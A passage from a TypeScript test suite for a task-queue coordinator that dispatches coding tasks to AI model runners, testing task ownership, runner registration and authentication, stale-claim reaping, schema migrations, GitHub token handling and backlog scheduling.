        assert.equal(owned?.task.status, 'executing');
      });
    });

    it('rejects a blank runnerId without wiping ownership or bypassing queued guards', () => {
      return withQueue('orch_blank_runner_id_', ({ queue }) => {
        const owned = queue.enqueue({
          repositoryName: 'agylity',
          prompt: 'Owned task',
          cascade: [{ model: 'gemini-4-argon', effort: 'high' }],
        });
        assert.equal(queue.claimNext({ runnerId: 'runner-owner' })?.status, 'claimed');

        const refusedCompletion = queue.updateTaskStatus(owned.id, {
          status: 'completed',
          runnerId: '',
        });
        assert.equal(refusedCompletion?.applied, false);
        assert.equal(queue.getTask(owned.id)?.status, 'claimed');
        assert.equal(queue.getTask(owned.id)?.runnerId, 'runner-owner');

        const queued = queue.enqueue({
          repositoryName: 'agylity',
          prompt: 'Queued task',
          cascade: [{ model: 'gemini-4-argon', effort: 'high' }],
        });
        const refusedTakeover = queue.updateTaskStatus(queued.id, {
          status: 'executing',
          runnerId: '',
        });
        assert.equal(refusedTakeover?.applied, false);
        assert.equal(queue.getTask(queued.id)?.status, 'queued');
        assert.equal(queue.getTask(queued.id)?.runnerId, undefined);
      });
    });

    it('refuses a runner report on a task it was never handed, keeping queued settlement internal', () => {
      return withQueue('orch_queued_settle_', ({ queue }) => {
        const task = queue.enqueue({
          repositoryName: 'agylity',
          prompt: 'Never claimed',
          cascade: [{ model: 'gemini-4-argon', effort: 'high' }],
        });

        const reported = queue.updateTaskStatus(task.id, {
          status: 'failed',
          runnerId: 'runner-opportunist',
          error: 'pretend failure',
        });
        assert.equal(reported?.applied, false);
        assert.equal(queue.getTask(task.id)?.status, 'queued');
        assert.equal(queue.getTask(task.id)?.runnerId, undefined);

        assert.equal(queue.updateTaskStatus(task.id, { status: 'aborted' })?.applied, true);
        assert.equal(queue.getTask(task.id)?.status, 'aborted');
      });
    });

    it('clears a stale active-task pointer so a runner whose last report was lost can claim again', () => {
      return withQueue('orch_active_stale_', ({ db, queue }) => {
        const first = queue.enqueue({
          repositoryName: 'agylity',
          prompt: 'First run',
          cascade: [{ model: 'gemini-4-argon', effort: 'high' }],
        });
        assert.equal(queue.claimNext({ runnerId: 'runner-stuck' })?.id, first.id);
        assert.equal(queue.runners.getRunner('runner-stuck')?.activeTaskId, first.id);

        db.getRawDb()
          .prepare("UPDATE swarm_tasks SET status = 'failed' WHERE id = ?")
          .run(first.id);
        assert.equal(queue.runners.getRunner('runner-stuck')?.activeTaskId, first.id);

        const second = queue.enqueue({
          repositoryName: 'agylity',
          prompt: 'Second run',
          cascade: [{ model: 'gemini-4-argon', effort: 'high' }],
        });
        const claimed = queue.claimNext({ runnerId: 'runner-stuck' });
        assert.equal(claimed?.id, second.id);
        assert.equal(queue.runners.getRunner('runner-stuck')?.activeTaskId, second.id);
      });
    });

    it('keeps a registration token exchangeable until the runner authenticates with it', () => {
      return withQueue('orch_reg_reuse_', ({ queue }) => {
        const reg = queue.runners.createRegistrationToken({ nameHint: 'crashy' });

        const first = queue.runners.exchangeRegistrationToken({
          registrationToken: reg.registrationToken,
          runnerId: 'runner-crashy',
        });

        const second = queue.runners.exchangeRegistrationToken({
          registrationToken: reg.registrationToken,
          runnerId: 'runner-crashy',
        });
        assert.notEqual(second.runnerToken, first.runnerToken);
        assert.equal(queue.runners.authenticateRunner(first.runnerToken).authenticated, false);
        assert.equal(
          queue.runners.authenticateRunner(second.runnerToken).runner?.runnerId,
          'runner-crashy'
        );

        queue.runners.markRegistrationTokenUsed('runner-crashy');
        assert.throws(
          () =>
            queue.runners.exchangeRegistrationToken({
              registrationToken: reg.registrationToken,
              runnerId: 'runner-crashy',
            }),
          /already been used/
        );

        queue.runners.markRegistrationTokenUsed('runner-crashy');
        assert.throws(
          () =>
            queue.runners.exchangeRegistrationToken({
              registrationToken: reg.registrationToken,
              runnerId: 'runner-crashy',
            }),
          /already been used/
        );
      });
    });

    it('authenticates fallback shared secret without length-mismatch short-circuit', () => {
      return withQueue('orch_shared_secret_', ({ queue }) => {
        const secret = 'shared-secret-value';

        assert.deepEqual(queue.runners.authenticateRunner(`  ${secret}  `, ` ${secret} `), {
          authenticated: true,
          viaSharedSecret: true,
        });
        assert.deepEqual(queue.runners.authenticateRunner('short', secret), {
          authenticated: false,
        });
        assert.deepEqual(queue.runners.authenticateRunner(`${secret}-extra-long`, secret), {
          authenticated: false,
        });
        assert.deepEqual(queue.runners.authenticateRunner('wrong-secret-values', secret), {
          authenticated: false,
        });
        assert.deepEqual(queue.runners.authenticateRunner('', secret), {
          authenticated: false,
        });
        assert.deepEqual(queue.runners.authenticateRunner(secret, ''), {
          authenticated: false,
        });
      });
    });

    it('refuses to re-register a runner an operator disabled', () => {
      return withQueue('orch_reg_disabled_', ({ queue }) => {
        const reg = queue.runners.createRegistrationToken({ nameHint: 'paused' });
        queue.runners.exchangeRegistrationToken({
          registrationToken: reg.registrationToken,
          runnerId: 'runner-paused',
        });
        queue.runners.setRunnerEnabled('runner-paused', false);

        assert.throws(
          () =>
            queue.runners.exchangeRegistrationToken({
              registrationToken: reg.registrationToken,
              runnerId: 'runner-paused',
            }),
          /disabled/
        );

        assert.equal(queue.runners.getRunner('runner-paused')?.enabled, false);
      });
    });

    it('records real elapsed work time (claimed_at to now) when reaping a stale claim', () => {
      return withQueue('orch_reap_duration_', ({ db, queue }) => {
        const task = queue.enqueue({
          repositoryName: 'agylity',
          prompt: 'Reap duration',
          cascade: [{ model: 'gemini-4-argon', effort: 'high' }],
        });
        queue.claimNext({ runnerId: 'runner-dead' });

        const nowMs = Date.now();
        db.getRawDb()
          .prepare('UPDATE swarm_tasks SET claimed_at = ?, heartbeat_at = ? WHERE id = ?')
          .run(
            new Date(nowMs - 45_000).toISOString(),
            new Date(nowMs - 20_000).toISOString(),
            task.id
          );

        const reaped = queue.reapStaleClaims(5_000, nowMs);
        assert.equal(reaped.length, 1);
        // Must reflect claimed_at -> now (45000ms), not the 20000ms lease age.
        assert.equal(reaped[0]!.durationMs, 45_000);
        assert.equal(reaped[0]!.status, 'failed');

        const fallback = queue.enqueue({
          repositoryName: 'agylity',
          prompt: 'Reap fallback',
          cascade: [{ model: 'gemini-4-argon', effort: 'high' }],
        });
        queue.claimNext({ runnerId: 'runner-dead-2' });
        db.getRawDb()
          .prepare('UPDATE swarm_tasks SET claimed_at = NULL, heartbeat_at = ? WHERE id = ?')
          .run(new Date(nowMs - 20_000).toISOString(), fallback.id);

        const reapedFallback = queue.reapStaleClaims(5_000, nowMs);
        assert.equal(reapedFallback.length, 1);
        assert.equal(reapedFallback[0]!.durationMs, 20_000);
      });
    });

    it('marks a reaped dead worker offline in the same cycle instead of refreshing its last_seen_at', () => {
      return withQueue('orch_reap_offline_', ({ db, queue }) => {
        const task = queue.enqueue({
          repositoryName: 'agylity',
          prompt: 'Reap offline',
          cascade: [{ model: 'gemini-4-argon', effort: 'high' }],
        });
        queue.claimNext({ runnerId: 'runner-dead' });
        assert.equal(queue.runners.getRunner('runner-dead')?.status, 'busy');

        const nowMs = Date.now();
        const staleBeat = new Date(nowMs - 20_000).toISOString();
        db.getRawDb()
          .prepare('UPDATE swarm_tasks SET claimed_at = ?, heartbeat_at = ? WHERE id = ?')
          .run(staleBeat, staleBeat, task.id);
        db.getRawDb()
          .prepare('UPDATE swarm_runners SET last_seen_at = ? WHERE runner_id = ?')
          .run(staleBeat, 'runner-dead');

        const reaped = queue.reapStaleClaims(5_000, nowMs);
        assert.equal(reaped.length, 1);
        assert.equal(queue.runners.getRunner('runner-dead')?.status, 'offline');
      });
    });

    it('prunes consumed registration tokens so repeated creation stays bounded', () => {
      return withQueue('orch_reg_prune_', ({ queue }) => {
        const total = 60;
        const tokens: string[] = [];
        for (let i = 0; i < total; i++) {
          const reg = queue.runners.createRegistrationToken({ nameHint: `runner-${i}` });
          tokens.push(reg.registrationToken);
          queue.runners.exchangeRegistrationToken({
            registrationToken: reg.registrationToken,
            runnerId: `worker-${i}`,
          });
        }

        assert.throws(
          () =>
            queue.runners.exchangeRegistrationToken({
              registrationToken: tokens[0]!,
              runnerId: 'worker-0',
            }),
          /Invalid runner registration token/
        );

        const newest = queue.runners.exchangeRegistrationToken({
          registrationToken: tokens[total - 1]!,
          runnerId: `worker-${total - 1}`,
        });
        assert.equal(newest.runner.runnerId, `worker-${total - 1}`);
      });
    });

    it('creates the v1 schema once and applies no migration on a second boot', () => {
      return withTempDir('queue_schema_v1_', (dir) => {
        const dbPath = path.join(dir, 'test.db');
        const db = new AppDatabase(dbPath);
        try {
          new TaskQueue(db);
          const raw = db.getRawDb();
          const columns = new Set(
            (raw.prepare('PRAGMA table_info(swarm_tasks)').all() as Array<{ name: string }>).map(
              (column) => column.name
            )
          );
          for (const expected of [
            'schedule_mode',
            'auto_create_pr',
            'pr_url',
            'expires_at',
            'num_turns',
            'total_tokens',
            'thinking_tokens',
          ]) {
            assert.ok(columns.has(expected), `v1 swarm_tasks should have ${expected}`);
          }
          const appliedMigrations = () =>
            (raw.prepare('SELECT COUNT(*) AS c FROM schema_migrations').get() as { c: number }).c;
          const afterFirstBoot = appliedMigrations();
          assert.ok(afterFirstBoot > 0, 'opening a fresh database must apply the baseline schema');
          // v2 carries the sentry ledger, so a delivery and its dedupe row can share one commit.
          for (const sentryTable of [
            'pool_state',
            'pool_milestones',
            'pool_samples',
            'probe_state',
            'early_reset_notice',
            'alert_events',
          ]) {
            assert.ok(
              (
                raw
                  .prepare("SELECT name FROM sqlite_master WHERE type = 'table' AND name = ?")
                  .get(sentryTable) as { name?: string } | undefined
              )?.name,
              `v2 should create ${sentryTable}`
            );
          }

          const second = new TaskQueue(db);
          assert.equal(
            appliedMigrations(),
            afterFirstBoot,
            'a second boot must not re-run migrations'
          );

          const task = second.enqueue({
            repositoryName: 'agylity',
            prompt: 'Post-migration enqueue',
            cascade: [{ model: 'gemini-4-argon', effort: 'high' }],
          });
          assert.equal(task.status, 'queued');
          assert.equal(task.taskNumber, 1);
          assert.equal(second.listTasks({ limit: 5 })[0]?.output, undefined);
        } finally {
          db.close();
        }
      });
    });

    it('carries a one-line summary for a no_changes row without shipping its transcript', () => {
      return withQueue('queue_summary_', ({ queue }) => {
        const task = queue.enqueue({
          repositoryName: 'agylity',
          prompt: 'Bug hunt',
          cascade: [{ model: 'claude-sonnet-5-5', effort: 'high' }],
        });
        queue.claimNext({ runnerId: 'runner-1' });
        queue.updateTaskStatus(task.id, {
          status: 'no_changes',
          runnerId: 'runner-1',
          output:
            '[tool] run_command: gh issue list\n\nChecked the last ten issues, all ten are fixed.',
        });

        const listed = queue.listTasks({ limit: 5 })[0]!;
        assert.equal(listed.output, undefined);
        assert.equal(listed.summary, 'Checked the last ten issues, all ten are fixed.');
        assert.equal(
          queue.getTask(task.id)?.summary,
          'Checked the last ten issues, all ten are fixed.'
        );

        const fencedTask = queue.enqueue({
          repositoryName: 'agylity',
          prompt: 'Fenced bug hunt',
          cascade: [{ model: 'claude-sonnet-5-5', effort: 'high' }],
        });
        queue.claimNext({ runnerId: 'runner-1' });
        queue.updateTaskStatus(fencedTask.id, {
          status: 'no_changes',
          runnerId: 'runner-1',
          output: [
            'Scanned the tree.',
            '```',
            'x'.repeat(4500),
            '```',
            'Everything in the tree already matches the spec.',
          ].join('\n'),
        });

        const fencedListed = queue.listTasks({ limit: 5 }).find((row) => row.id === fencedTask.id)!;
        assert.equal(fencedListed.output, undefined);
        assert.equal(fencedListed.summary, 'Everything in the tree already matches the spec.');
        assert.equal(queue.getTask(fencedTask.id)?.summary, fencedListed.summary);
      });
    });

    it('migrates a legacy settings table additively through the shared schema helper', () => {
      return withTempDir('orch_settings_migrate_', (dir) => {
        const dbPath = path.join(dir, 'legacy_settings.db');

        // Seed a settings table that predates updated_at; AppDatabase must upgrade it on open.
        const seed = new DatabaseSync(dbPath);
        seed.exec(`
        CREATE TABLE settings (
          key TEXT PRIMARY KEY,
          value TEXT NOT NULL
        );
      `);
        seed.close();

        const db = new AppDatabase(dbPath);
        try {
          const columns = new Set(
            (
              db.getRawDb().prepare('PRAGMA table_info(settings)').all() as Array<{ name: string }>
            ).map((column) => column.name)
          );
          assert.ok(columns.has('updated_at'), 'legacy settings should gain updated_at');

          db.set('probe', 'value');
          assert.equal(db.get('probe'), 'value');
        } finally {
          db.close();
        }
      });
    });
  });
  describe('6. Runner GitHub Credential Handoff', () => {
    const captureWarnings = () => {
      const warnings: unknown[][] = [];
      const log = {
        namespace: undefined,
        debug: () => {},
        info: () => {},
        warn: (...args: unknown[]) => {
          warnings.push(args);
        },
        error: () => {},
        child: () => log,
        setLevel: () => {},
        getLevel: () => 'info',
        addSink: () => () => {},
        removeSink: () => {},
        clearSinks: () => {},
        setSinks: () => {},
      } as unknown as Logger;
      return { log, warnings };
    };

    it('boots without a local token instead of refusing to start', () => {
      assert.doesNotThrow(() => warnLegacyGithubToken(captureWarnings().log, {}));
    });

    it('warns loudly that a runner-local GITHUB_TOKEN is ignored', () => {
      const { log, warnings } = captureWarnings();

      warnLegacyGithubToken(log, { GITHUB_TOKEN: 'ghp_legacy_runner' });

      assert.equal(warnings.length, 1);
      assert.match(String(warnings[0]?.[0]), /Ignoring GITHUB_TOKEN/);
      assert.match(String(warnings[0]?.[0]), /coordinator/);
    });

    it('stays quiet for a blank token', () => {
      const { log, warnings } = captureWarnings();

      warnLegacyGithubToken(log, { GITHUB_TOKEN: '   ' });

      assert.equal(warnings.length, 0);
    });

    const liveCoordinator = (dir: string) => {
      const store = new ConfigStore(path.join(dir, 'test.db'), { coordinatorEnabled: true });
      const sentryState = new SentryStateManager({ db: store.getDatabase() });
      sentryState.setState({
        version: 1,
        lastProbeAt: new Date().toISOString(),
        lastProbeSource: 'connect_rpc',
        pools: {
          gemini: {
            resetTime: new Date(Date.now() + 3600000).toISOString(),
            remainingFraction: 0.8,
            firedMilestones: [],
            lastAlertSentAt: null,
          },
        },
      });
      return { store, coordinator: new Coordinator({ configStore: store, sentryState }) };
    };

    it('withholds a GitHub-remote task when the coordinator holds no token', async () => {
      return withTempDir('orch_lease_guard_', async (dir) => {
        const { store, coordinator } = liveCoordinator(dir);

        try {
          const task = coordinator.queue.enqueue({
            repositoryName: 'OtterBoops/agylity',
            cloneUrl: 'https://github.com/OtterBoops/agylity.git',
            prompt: 'Needs a credential to clone',
            cascade: [{ model: 'gemini-4-hydrogen', effort: 'high' }],
          });
          const blocks: string[] = [];

          const claimed = await coordinator.pollForTask({
            runnerId: 'runner-no-token',
            timeoutMs: 0,
            leaseGithubTasks: false,
            onLeaseBlocked: (blocked, reason) => blocks.push(`${blocked.id}:${reason}`),
          });

          assert.equal(claimed, null);
          assert.deepEqual(blocks, [`${task.id}:missing_github_token`]);
          assert.equal(coordinator.queue.getTask(task.id)?.status, 'queued');
        } finally {
          store.close();
        }
      });
    });

    it('still leases a local checkout when no token is configured', async () => {
      return withTempDir('orch_lease_local_', async (dir) => {
        const { store, coordinator } = liveCoordinator(dir);

        try {
          const task = coordinator.queue.enqueue({
            repositoryName: 'local-repo',
            repositoryPath: path.join(dir, 'repo'),
            prompt: 'Runs against a local checkout',
            cascade: [{ model: 'gemini-4-hydrogen', effort: 'high' }],
          });
          const blocks: string[] = [];

          const claimed = await coordinator.pollForTask({
            runnerId: 'runner-no-token',
            timeoutMs: 0,
            leaseGithubTasks: false,
            onLeaseBlocked: (blocked, reason) => blocks.push(`${blocked.id}:${reason}`),
          });

          assert.equal(claimed?.id, task.id);
          assert.deepEqual(blocks, []);
        } finally {
          store.close();
        }
      });
    });
  });
  describe('7. Runner Identity Stability & List Hygiene', () => {
    const recordingNotifier = (notices: InfoNotice[]) => ({
      channelName: 'recording',
      initialize: async () => {},
      notifyQuotaAlert: async () => ({ delivered: true, results: {} }),
      notifyDispatchStatus: async () => {},
      notifyInfo: async (notice: InfoNotice) => {
        notices.push(notice);
      },
      shutdown: async () => {},
    });

    const drainNotifier = () => new Promise<void>((resolve) => setImmediate(resolve));

    it('derives the worker id from the configured name, not the container hostname', () => {
      const w = new RemoteSwarmRunner({
        coordinatorUrl: 'http://127.0.0.1:1',
        runnerName: 'worker-homelab',
      });
      // os.hostname() is the container id, so it changes on every recreate.
      assert.equal(w.getRunnerId(), 'worker-homelab');
      assert.ok(!w.getRunnerId().startsWith('runner-'));
    });

    it('still honours an explicit worker id over the name', () => {
      const w = new RemoteSwarmRunner({
        coordinatorUrl: 'http://127.0.0.1:1',
        runnerId: 'explicit-id',
        runnerName: 'worker-homelab',
      });
      assert.equal(w.getRunnerId(), 'explicit-id');
    });

    it('prunes offline workers past the grace period, keeping live ones', () => {
      return withQueue('orch_prune_', ({ db, queue }) => {
        queue.runners.registerRunnerHeartbeat({
          runnerId: 'live-idle',
          name: 'live-idle',
          status: 'idle',
        });
        queue.runners.registerRunnerHeartbeat({
          runnerId: 'live-busy',
          name: 'live-busy',
          status: 'busy',
        });
        for (let i = 0; i < 30; i++) {
          queue.runners.registerRunnerHeartbeat({
            runnerId: `dead-${i}`,
            name: `dead-${i}`,
            status: 'offline',
          });
        }
        const stale = new Date(Date.now() - 60 * 60 * 1000).toISOString();
        db.getRawDb().prepare('UPDATE swarm_runners SET last_seen_at = ?').run(stale);

        queue.runners.pruneOldRunners();
        assert.deepEqual(
          queue.runners
            .listRunners()
            .map((w) => w.runnerId)
            .sort(),
          ['live-busy', 'live-idle']
        );
      });
    });

    it('leaves a just-offline worker visible inside the grace period', () => {
      return withQueue('orch_prune_grace_', ({ queue }) => {
        queue.runners.registerRunnerHeartbeat({
          runnerId: 'dead-now',
          name: 'dead-now',
          status: 'offline',
        });
        // The reaper marks a worker offline the moment it goes quiet; that transition must be observable rather than deleted in the same cycle.
        queue.runners.pruneOldRunners();
        assert.equal(queue.runners.listRunners().length, 1);
        assert.equal(queue.runners.listRunners()[0]?.status, 'offline');
      });
    });

    it('logs the runner a stale claim marks offline and the rows it prunes', () => {
      return withTempDir('orch_reap_offline_log_', (dir) => {
        const db = new AppDatabase(path.join(dir, 'test.db'));
        const memory = createMemorySink();
        const detach = logger.addSink(memory.sink);

        try {
          const coordinator = new Coordinator({
            configStore: new ConfigStore(db, {}),
            logger: createLogger({ minLevel: 'debug', sinks: [memory.sink] }),
          });
          coordinator.queue.runners.registerRunnerHeartbeat({
            runnerId: 'runner-quiet',
            name: 'runner-quiet',
            status: 'busy',
          });
          coordinator.queue.runners.registerRunnerHeartbeat({
            runnerId: 'runner-old',
            name: 'runner-old',
            status: 'offline',
          });
          const quietSince = new Date(Date.now() - 20 * 60 * 1000).toISOString();
          const ancient = new Date(Date.now() - 2 * 60 * 60 * 1000).toISOString();
          db.getRawDb()
            .prepare('UPDATE swarm_runners SET last_seen_at = ? WHERE runner_id = ?')
            .run(quietSince, 'runner-quiet');
          db.getRawDb()
            .prepare('UPDATE swarm_runners SET last_seen_at = ? WHERE runner_id = ?')
            .run(ancient, 'runner-old');

          coordinator.reapStaleClaims();

          const lines = memory.records.filter((record) => record.level === 'info');
          assert.ok(
            lines.some(
              (record) =>
                record.formatted.includes('offline after a missed heartbeat') &&
                record.formatted.includes('runner-quiet')
            ),
            'a runner dropped by a stale claim must be named'
          );
          assert.ok(
            lines.some(
              (record) =>
                record.formatted.includes('Pruned') &&
                record.formatted.includes('runner-old') &&
                record.formatted.includes('runner-quiet')
            ),
            'pruning must report the rows it removed'
          );
        } finally {
          detach();

          db.close();
        }
      });
    });

    it('alerts once when an online runner drops offline, then stays quiet', async () => {
      return withTempDir('orch_runner_health_offline_', async (dir) => {
        const db = new AppDatabase(path.join(dir, 'test.db'));

        try {
          const notices: InfoNotice[] = [];
          const coordinator = new Coordinator({
            configStore: new ConfigStore(db, {}),
            notifier: recordingNotifier(notices),
          });
          coordinator.queue.runners.registerRunnerHeartbeat({
            runnerId: 'runner-quiet',
            name: 'Runner Quiet',
            status: 'busy',
          });
          db.getRawDb()
            .prepare('UPDATE swarm_runners SET last_seen_at = ? WHERE runner_id = ?')
            .run(new Date(Date.now() - 20 * 60 * 1000).toISOString(), 'runner-quiet');

          coordinator.reapStaleClaims();
          await drainNotifier();

          assert.equal(notices.length, 1);
          assert.equal(notices[0]!.kind, 'runner_health');
          assert.equal(notices[0]!.title, 'Runner health');
          assert.match(notices[0]!.message, /Runner Quiet/);

          coordinator.reapStaleClaims();
          await drainNotifier();
          assert.equal(notices.length, 1, 'an already-offline runner must not alert again');
        } finally {
          db.close();
        }
      });
    });

    it('names an expired lease in a runner_health notice', async () => {
      return withTempDir('orch_runner_health_lease_', async (dir) => {
        const db = new AppDatabase(path.join(dir, 'test.db'));

        try {
          const notices: InfoNotice[] = [];
          const coordinator = new Coordinator({
            configStore: new ConfigStore(db, {}),
            notifier: recordingNotifier(notices),
          });
          const task = coordinator.queue.enqueue({
            repositoryName: 'agylity',
            prompt: 'Expire this lease',
            cascade: [{ model: 'gemini-4-argon', effort: 'high' }],
          });
          coordinator.queue.claimNext({ runnerId: 'runner-stalled' });
          db.getRawDb()
            .prepare('UPDATE swarm_tasks SET claimed_at = ?, heartbeat_at = ? WHERE id = ?')
            .run(
              new Date(Date.now() - 20 * 60 * 1000).toISOString(),
              new Date(Date.now() - 20 * 60 * 1000).toISOString(),
              task.id
            );

          coordinator.reapStaleClaims();
          await drainNotifier();

          const leaseNotices = notices.filter((notice) => notice.kind === 'runner_health');
          assert.equal(leaseNotices.length, 1);
          assert.match(leaseNotices[0]!.message, new RegExp(`#${task.id}`));
        } finally {
          db.close();
        }
      });
    });

    it('leaves runner_health delivery silent when the kind is switched off', async () => {
      return withTempDir('orch_runner_health_off_', async (dir) => {
        const db = new AppDatabase(path.join(dir, 'test.db'));

        try {
          const notices: InfoNotice[] = [];
          const coordinator = new Coordinator({
            configStore: new ConfigStore(db, {
              notificationTypes: { ...DEFAULT_NOTIFICATION_TYPES, runner_health: false },
            }),
            notifier: recordingNotifier(notices),
          });
          coordinator.queue.runners.registerRunnerHeartbeat({
            runnerId: 'runner-quiet',
            name: 'Runner Quiet',
            status: 'idle',
          });
          db.getRawDb()
            .prepare('UPDATE swarm_runners SET last_seen_at = ? WHERE runner_id = ?')
            .run(new Date(Date.now() - 20 * 60 * 1000).toISOString(), 'runner-quiet');

          coordinator.reapStaleClaims();
          await drainNotifier();

          assert.equal(notices.length, 0);
        } finally {
          db.close();
        }
      });
    });
  });

  describe('8. Standing Tasks & Automated Pre-Reset Quota-Burn Scheduler', () => {
    it('performs CRUD operations on routine tasks in TaskQueue', () => {
      return withQueue('orch_routine_crud_', ({ queue }) => {
        assert.deepEqual(queue.listRoutineTasks(), []);

        const created = queue.createRoutineTask({
          title: 'Claude Bug Hunter',
          prompt: 'Audit repo and submit issue',
          repositoryId: 'agylity',
          cascade: [{ model: 'claude-sonnet-5-5', effort: 'high' }],
          triggerBeforeResetHours: 12,
        });

        assert.ok(created.id.startsWith('routine-'));
        assert.equal(created.title, 'Claude Bug Hunter');
        assert.deepEqual(created.cascade, [{ model: 'claude-sonnet-5-5', effort: 'high' }]);
        assert.equal(created.triggerBeforeResetHours, 12);
        assert.equal(created.enabled, true);

        const fetched = queue.getRoutineTask(created.id);
        assert.equal(fetched?.id, created.id);

        const updated = queue.updateRoutineTask(created.id, {
          title: 'Claude Bug Hunter v2',
          triggerBeforeResetHours: 14,
          enabled: false,
          lastTriggeredResetTime: '2026-11-08T01:30:44Z',
        });
        assert.equal(updated?.title, 'Claude Bug Hunter v2');
        assert.equal(updated?.triggerBeforeResetHours, 14);
        assert.equal(updated?.enabled, false);
        assert.equal(updated?.lastTriggeredResetTime, '2026-11-08T01:30:44Z');

        const deleted = queue.deleteRoutineTask(created.id);
        assert.equal(deleted, true);
        assert.equal(queue.getRoutineTask(created.id), undefined);
      });
    });

    it('performs CRUD operations on backlog tasks in TaskQueue', () => {
      return withQueue('orch_backlog_crud_', ({ queue }) => {
        assert.deepEqual(queue.listBacklogTasks(), []);

        const created = queue.createBacklogTask({
          title: 'Implement feature X',
          prompt: 'Full prompt details',
          repositoryId: 'agylity',
          cascade: [
            { model: 'gemini-4-hydrogen', effort: 'medium' },
            { model: 'gemini-4-argon', effort: 'high' },
          ],
        });

        assert.ok(created.id.startsWith('backlog-'));
        assert.equal(created.taskNumber, 1);
        assert.equal(created.title, 'Implement feature X');
        assert.deepEqual(created.cascade, [
          { model: 'gemini-4-hydrogen', effort: 'medium' },
          { model: 'gemini-4-argon', effort: 'high' },
        ]);
        assert.equal(created.status, 'pending');
        assert.equal(created.attemptCount, 0);

        const fetched = queue.getBacklogTask(created.id);
        assert.equal(fetched?.id, created.id);

        const next = queue.getNextEligibleBacklogTask();
        assert.equal(next?.id, created.id);

        const updated = queue.updateBacklogTask(created.id, {
          title: 'Implement feature X (revised)',
          status: 'dispatched',
          attemptCount: 1,
          swarmTaskId: 'task-123',
        });
        assert.equal(updated?.title, 'Implement feature X (revised)');
        assert.equal(updated?.status, 'dispatched');
        assert.equal(updated?.attemptCount, 1);
        assert.equal(updated?.swarmTaskId, 'task-123');

        const deleted = queue.deleteBacklogTask(created.id);
        assert.equal(deleted, true);
        assert.equal(queue.getBacklogTask(created.id), undefined);
      });
    });

    it('keeps a paused backlog row paused through an abort and never re-dispatches it', async () => {
      return withCoordinator(
        'orch_backlog_paused_',
        (dir) => ({
          coordinatorEnabled: true,
          backlogAutoDispatch: true,
          defaultDispatchModel: 'claude-sonnet-5-5',
          poolGroupPolicies: {
            claude: { alertsEnabled: true, dispatchEnabled: true },
            gemini: { alertsEnabled: true, dispatchEnabled: true },
          },
          repositories: [
            {
              id: 'agylity',
              name: 'OtterBoops/agylity',
              path: dir,
              cloneUrl: 'https://github.com/OtterBoops/agylity',
              defaultBranch: 'main',
            },
          ],
        }),
        async ({ coordinator }) => {
          const origin = coordinator.queue.createBacklogTask({
            title: 'Pausable item',
            prompt: 'Work',
            repositoryId: 'agylity',
            cascade: [{ model: 'claude-sonnet-5-5', effort: 'high' }],
          });
          const run = coordinator.queue.enqueue({
            repositoryId: 'agylity',
            repositoryName: 'agylity',
            prompt: 'Work',
            tier: 'backlog',
            originId: origin.id,
            originNumber: origin.taskNumber,
            originTitle: origin.title,
            cascade: [{ model: 'claude-sonnet-5-5', effort: 'high' }],
            scheduleMode: 'immediate',
          });
          coordinator.queue.updateBacklogTask(origin.id, {
            status: 'dispatched',
            attemptCount: 1,
            swarmTaskId: run.id,
          });

          coordinator.queue.updateBacklogTask(origin.id, { status: 'paused' });
          await coordinator.cancelTask(run.id);

          // A late abort must not hand the row back to the evaluator as a retryable pending row.
          assert.equal(coordinator.queue.getBacklogTask(origin.id)?.status, 'paused');
          assert.equal(coordinator.queue.getNextEligibleBacklogTask(), undefined);

          const snapshots: QuotaSnapshot[] = [
            {
              poolId: 'claude',
              poolGroup: 'claude',
              displayName: 'Claude and GPT models',
              remainingFraction: 0.6,
              resetTime: '2026-11-08T01:30:44Z',
              hoursUntilReset: 1,
              models: ['Claude Sonnet'],
            },
          ];

          coordinator.setLastManualDispatchAt(Date.now() - 3 * 3600 * 1000);
          const whilePaused = await coordinator.triggerEligibleAutonomousTasks(snapshots);
          assert.equal(whilePaused.length, 0);
          assert.equal(coordinator.queue.getBacklogTask(origin.id)?.status, 'paused');

          coordinator.queue.updateBacklogTask(origin.id, { status: 'pending' });
          const afterResume = await coordinator.triggerEligibleAutonomousTasks(snapshots);
          assert.equal(afterResume.length, 1);
          assert.equal(afterResume[0]?.tier, 'backlog');
          assert.equal(afterResume[0]?.originId, origin.id);
          assert.equal(coordinator.queue.getBacklogTask(origin.id)?.status, 'dispatched');
        }
      );
    });

    it('skips pending backlog tasks with open blockers and dispatches once unblocked', async () => {
      return withCoordinator(
        'orch_blocked_backlog_',
        (dir) => ({
          coordinatorEnabled: true,
          backlogAutoDispatch: true,
          defaultDispatchModel: 'gemini-4-hydrogen',
          poolGroupPolicies: {
            claude: { alertsEnabled: true, dispatchEnabled: true },
            gemini: { alertsEnabled: true, dispatchEnabled: true },
          },
          repositories: [
            {
              id: 'repo-1',
              name: 'repo-1',
              path: path.join(dir, 'repo-1'),
              defaultBranch: 'main',
            },
          ],
        }),
        async ({ coordinator }) => {
          const blocked = coordinator.queue.createBacklogTask({
            title: 'Blocked item',
            prompt: 'Wait for #42',
            repositoryId: 'repo-1',
            cascade: [{ model: 'gemini-4-hydrogen', effort: 'high' }],
            blockedBy: [42],
          });
          const unblocked = coordinator.queue.createBacklogTask({
            title: 'Ready item',
            prompt: 'Run now',
            repositoryId: 'repo-1',
            cascade: [{ model: 'gemini-4-hydrogen', effort: 'high' }],
          });
          const snapshots: QuotaSnapshot[] = [
            {
              poolId: 'gemini',
              poolGroup: 'gemini',
              displayName: 'Gemini',
              remainingFraction: 0.9,
              resetTime: new Date(Date.now() + 2 * 3600 * 1000).toISOString(),
              hoursUntilReset: 2,
              models: ['gemini-4-hydrogen'],
            },
          ];

          coordinator.setLastManualDispatchAt(Date.now() - 3 * 3600 * 1000);
          const firstTick = await coordinator.triggerEligibleAutonomousTasks(snapshots);
          assert.equal(firstTick.length, 1);
          assert.equal(firstTick[0]?.originId, unblocked.id);
          assert.equal(coordinator.queue.getBacklogTask(blocked.id)?.status, 'pending');

          coordinator.queue.updateBacklogTask(blocked.id, { blockedBy: [] });
          coordinator.queue.updateTaskStatus(firstTick[0].id, { status: 'completed' });
          coordinator.queue.updateBacklogTask(unblocked.id, { status: 'completed' });
          const secondTick = await coordinator.triggerEligibleAutonomousTasks(snapshots);
          assert.equal(secondTick.length, 1);
          assert.equal(secondTick[0]?.originId, blocked.id);
        }
      );
    });

    it('keeps backlog staged by default until Run Backlog is armed, then auto-disarms when drained', async () => {
      return withCoordinator(
        'orch_backlog_manual_run_',
        (dir) => ({
          coordinatorEnabled: true,
          defaultDispatchModel: 'gemini-4-hydrogen',
          repositories: [
            {
              id: 'repo-1',
